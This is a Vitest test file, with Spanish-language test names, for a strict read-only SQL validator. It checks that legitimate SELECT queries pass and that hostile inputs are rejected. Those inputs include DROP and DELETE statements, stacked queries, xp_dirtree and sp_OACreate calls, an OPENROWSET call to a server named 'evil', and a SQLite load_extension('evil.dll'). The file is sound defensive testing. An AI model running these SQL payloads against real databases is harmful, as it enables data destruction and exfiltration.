import { describe, expect, it } from 'vitest';
import { validateReadOnlySql } from '../electron/services/sqlValidator';

describe('validateReadOnlySql (modo solo lectura estricto multi-capa)', () => {
  it('permite consultas SELECT avanzadas legítimas (REPLACE, OFFSET/FETCH, CTE, columnas entre corchetes)', () => {
    expect(
      validateReadOnlySql(`
        SELECT TOP 100
          p.Nombre,
          REPLACE(p.Codigo, '-', '') AS CodigoLimpio,
          p.[Update] AS FechaActualizacion,
          i.Stock
        FROM dbo.Productos p
        INNER JOIN dbo.Inventario i ON p.ProductoID = i.ProductoID
        WHERE p.Nombre LIKE '%DELETE FROM dbo.Productos;%' -- texto dentro de comillas no se bloquea
        ORDER BY i.Stock DESC;
      `).allowed
    ).toBe(true);

    expect(
      validateReadOnlySql(`
        SELECT ClienteID, Nombre
        FROM dbo.Clientes
        ORDER BY ClienteID
        OFFSET 0 ROWS FETCH NEXT 25 ROWS ONLY;
      `).allowed
    ).toBe(true);

    expect(
      validateReadOnlySql(`
        WITH VentasMes AS (
          SELECT ClienteID, SUM(Total) AS Monto
          FROM dbo.Ventas
          GROUP BY ClienteID
        )
        SELECT TOP 10 * FROM VentasMes ORDER BY Monto DESC;
      `).allowed
    ).toBe(true);

    expect(
      validateReadOnlySql(
        'SELECT "id", REPLACE("telefono", \' \', \'\') AS tel, "delete" FROM "clientes" LIMIT 20;',
        'sqlite'
      ).allowed
    ).toBe(true);
  });

  it('bloquea cualquier operación DML (INSERT, UPDATE, DELETE, MERGE, REPLACE INTO)', () => {
    expect(validateReadOnlySql('DELETE FROM dbo.Productos WHERE ProductoID = 1').allowed).toBe(false);
    expect(validateReadOnlySql('UPDATE dbo.Inventario SET Stock = 0').allowed).toBe(false);
    expect(validateReadOnlySql("INSERT INTO dbo.Categorias (Nombre) VALUES ('X')").allowed).toBe(false);
    expect(
      validateReadOnlySql('MERGE INTO dbo.Productos USING dbo.Staging ON 1=1 WHEN MATCHED THEN DELETE;').allowed
    ).toBe(false);
    expect(
      validateReadOnlySql("REPLACE INTO Categorias (CategoriaID, Nombre) VALUES (1, 'X');", 'sqlite').allowed
    ).toBe(false);
  });

  it('bloquea cualquier DDL, EXEC, procedimientos extendidos xp_/sp_OA y SELECT INTO', () => {
    expect(validateReadOnlySql('DROP TABLE dbo.Productos').allowed).toBe(false);
    expect(validateReadOnlySql('TRUNCATE TABLE dbo.Ventas').allowed).toBe(false);
    expect(validateReadOnlySql('ALTER TABLE dbo.Clientes ADD Test INT').allowed).toBe(false);
    expect(validateReadOnlySql('CREATE TABLE dbo.Nueva (Id INT)').allowed).toBe(false);
    expect(validateReadOnlySql('EXEC dbo.sp_EliminarTodo').allowed).toBe(false);
    expect(validateReadOnlySql("EXECUTE sp_executesql N'DELETE FROM dbo.Ventas'").allowed).toBe(false);
    expect(validateReadOnlySql('SELECT * INTO dbo.Copia FROM dbo.Productos').allowed).toBe(false);
    expect(validateReadOnlySql('SELECT * INTO #TempTabla FROM dbo.Productos').allowed).toBe(false);
    expect(validateReadOnlySql("SELECT 1 EXEC xp_dirtree 'C:\\'").allowed).toBe(false);
    expect(validateReadOnlySql('SELECT 1 EXEC sp_OACreate').allowed).toBe(false);
  });

  it('bloquea ataques T-SQL sin punto y coma, lotes GO, transacciones y cambio de BD (USE)', () => {
    expect(validateReadOnlySql('SELECT 1\nDELETE FROM dbo.Productos').allowed).toBe(false);
    expect(validateReadOnlySql('SELECT 1\nUSE master').allowed).toBe(false);
    expect(validateReadOnlySql('SELECT 1\nDISABLE TRIGGER ALL ON DATABASE').allowed).toBe(false);
    expect(validateReadOnlySql('SELECT 1\nENABLE TRIGGER ALL ON DATABASE').allowed).toBe(false);
    expect(validateReadOnlySql('SELECT 1\nDECLARE @x INT SET @x = 1').allowed).toBe(false);
    expect(validateReadOnlySql('SELECT 1\nBEGIN TRANSACTION').allowed).toBe(false);
    expect(validateReadOnlySql('SELECT 1\nBEGIN TRAN').allowed).toBe(false);
    expect(validateReadOnlySql("SELECT 1\nWAITFOR DELAY '00:00:10'").allowed).toBe(false);
    expect(validateReadOnlySql('SELECT 1\nGO\nSELECT 2').allowed).toBe(false);
  });

  it('bloquea SSRF/exfiltración SQL Server (OPENROWSET/OPENQUERY) y extensiones SQLite', () => {
    expect(
      validateReadOnlySql(
        "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=evil;Trusted_Connection=yes;', 'SELECT 1')"
      ).allowed
    ).toBe(false);
    expect(validateReadOnlySql("SELECT * FROM OPENQUERY(LinkedSrv, 'SELECT 1')").allowed).toBe(false);
    expect(validateReadOnlySql("SELECT load_extension('evil.dll');", 'sqlite').allowed).toBe(false);
    expect(validateReadOnlySql("ATTACH DATABASE 'otro.db' AS otro;", 'sqlite').allowed).toBe(false);
    expect(validateReadOnlySql('PRAGMA writable_schema = ON;', 'sqlite').allowed).toBe(false);
  });

  it('bloquea comentarios anidados maliciosos y cadenas/comentarios sin cerrar', () => {
    expect(validateReadOnlySql('SELECT 1; DROP TABLE dbo.Productos;').allowed).toBe(false);
    expect(validateReadOnlySql('/* externo /* anidado */ */ UPDATE dbo.Productos SET Precio = 1').allowed).toBe(false);
    expect(validateReadOnlySql('SELECT * FROM dbo.Productos /* comentario sin cerrar').allowed).toBe(false);
    expect(validateReadOnlySql("SELECT 'cadena sin cerrar FROM dbo.Productos").allowed).toBe(false);
    expect(validateReadOnlySql('SELECT [identificador sin cerrar FROM dbo.Productos').allowed).toBe(false);
    expect(validateReadOnlySql('-- solo comentario').allowed).toBe(false);
    expect(validateReadOnlySql('   ').allowed).toBe(false);
  });
});
